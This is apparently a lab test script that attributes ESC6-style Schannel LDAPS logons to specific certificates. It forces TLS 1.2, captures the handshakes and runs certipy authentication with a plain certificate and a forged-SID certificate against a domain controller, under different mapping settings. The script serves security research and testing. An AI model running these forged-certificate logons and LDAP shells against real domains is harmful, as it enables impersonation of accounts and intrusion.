#!/usr/bin/env bash
# R3b block 4a, row 15: per-certificate attribution for the ESC6b Schannel
# logon. The DC negotiates TLS 1.3 by default, which encrypts the client
# Certificate message, so this run forces TLS 1.2 through an OPENSSL_CONF
# system_default. The TLS 1.2 handshake then carries the client certificate
# in clear, and the serial in the capture identifies which certificate made
# the bind. The mapping result is checked against the TLS 1.3 run.
set -uo pipefail
BR="${BR:-patched-3932}"
. "$(dirname "$0")/../r3/lib.sh"
OUT="$BASE/evidence/03-attacks/esc6/block4a"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
r3_push_ps
push "$DC01_NAME" r3/ps/r3-25-dc-security-events.ps1
kali "mkdir -p /tmp/r3/$BR"
LOG="$OUT/15-attrib-tls12.log"; : > "$LOG"
lg() { log "$*" | tee -a "$LOG"; }

kali "cat > /tmp/r3/$BR/tls12.cnf <<'CNF'
openssl_conf = default_conf
[default_conf]
ssl_conf = ssl_sect
[ssl_sect]
system_default = system_default_sect
[system_default_sect]
MinProtocol = TLSv1.2
MaxProtocol = TLSv1.2
CNF
echo TLS12_CONF_WRITTEN" | tee -a "$LOG"

ldaps_tls12() { local pfx="$1" tag="$2"
  kali "cd /tmp/r3/$BR && rm -f $tag.pcap $tag-clientcert.txt && (timeout 120 sh -c 'echo kali | sudo -S tcpdump -i eth1 -U -w $tag.pcap tcp port 636' >/dev/null 2>&1 &) && sleep 4 && printf 'whoami\\nexit\\n' | OPENSSL_CONF=/tmp/r3/$BR/tls12.cnf timeout 110 certipy auth -pfx $pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > ldap-$tag.txt 2>&1; echo RC=\$? >> ldap-$tag.txt; sleep 3; echo kali | sudo -S pkill -f $tag.pcap >/dev/null 2>&1; sleep 1; tshark -r $tag.pcap -Y 'tls.handshake.type==11 && ip.src==10.0.0.50' -T fields -e x509af.serialNumber 2>/dev/null | head -3 > $tag-clientcert.txt; tshark -r $tag.pcap -Y 'tls.handshake.type==2' -T fields -e tls.handshake.extensions.supported_version 2>/dev/null | head -1 > $tag-tlsver.txt; echo PCAP_CLIENT_SERIALS=\$(tr '\n' '|' < $tag-clientcert.txt) >> ldap-$tag.txt; echo PCAP_TLS_VERSION=\$(cat $tag-tlsver.txt) >> ldap-$tag.txt"
}

cell() { local pfx="$1" cmm="$2" tag="$3" t0 t1 res
  lg "cell $tag CMM $cmm"
  set_dc 2 "$cmm" "$tag" | tail -2 | tee -a "$LOG"
  t0=$(gc "$DC01_NAME" 60000 -Command "Get-Date -Format 'dd/MM/yyyy HH:mm:ss'" | tr -d '\r' | grep -aE '^[0-9]{2}/' | tail -1)
  ldaps_tls12 "$pfx" "$tag"
  t1=$(gc "$DC01_NAME" 60000 -Command "Get-Date -Format 'dd/MM/yyyy HH:mm:ss'" | tr -d '\r' | grep -aE '^[0-9]{2}/' | tail -1)
  kali "echo DC_TIME_WINDOW=$t0..$t1 >> ldap-$tag.txt"
  lg "  dc time: $t0 .. $t1"
  res=$(kali "grep -aE 'u:LAB|Failed to connect|Server did not return|RC=|PCAP_CLIENT_SERIALS|PCAP_TLS_VERSION' ldap-$tag.txt | head -4 | tr '\n' ' '")
  lg "  result: $res"
}

lg "1. SCBE=2, CMM 0x1F"
set_dc 2 0x1F 4a-attrib-scbe2 | tail -2 | tee -a "$LOG"

lg "2. serials of the two certificates"
kali "cd /tmp/r3/$BR && for n in plain forge-sid-alice; do printf '%s ' \$n; openssl x509 -in \$n.pem -noout -serial 2>/dev/null; done" | tee -a "$LOG"

lg "3. binds with the client certificate visible (TLS 1.2)"
cell plain.pfx 0x1F attrib-plain-1F
cell forge-sid-alice.pfx 0x1F attrib-forge-1F
cell plain.pfx 0x18 attrib-plain-18
cell forge-sid-alice.pfx 0x18 attrib-forge-18

lg "4. security events for the window"
gc "$DC01_NAME" 240000 -Command "& 'C:\lab\r3-25-dc-security-events.ps1' -Minutes 20 -Tag 4a-attrib" | tail -2 | tee -a "$LOG"
pull "$DC01_NAME" 'C:\lab\export\r3-sec-4a-attrib.xml' "$OUT/sec-4a-attrib.xml"

lg "5. restore CMM 0x18"
set_dc 2 0x18 4a-attrib-restore | tail -2 | tee -a "$LOG"

pull_kali_dir "/tmp/r3/$BR" "$OUT/kali" 2>/dev/null || true
{
  echo "row 15 per-cert attribution (TLS 1.2 capture), branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  kali "cd /tmp/r3/$BR && for n in plain forge-sid-alice; do printf '%s ' \$n; openssl x509 -in \$n.pem -noout -serial -subject; done"
  for t in attrib-plain-1F attrib-forge-1F attrib-plain-18 attrib-forge-18; do
    echo "--- $t ---"
    grep -aE 'after_scbe|after_cmm_hex' "$OUT/state-dc-$t.txt" 2>/dev/null
    grep -aE 'u:LAB|Failed to connect|Server did not return|RC=|PCAP_CLIENT_SERIALS|PCAP_TLS_VERSION|DC_TIME_WINDOW' "$OUT/kali/ldap-$t.txt" 2>/dev/null | head -8
  done
} > "$OUT/summary-attrib.txt"
cat "$OUT/summary-attrib.txt"
echo "RESULT: ITEM15_ATTRIB_DONE"
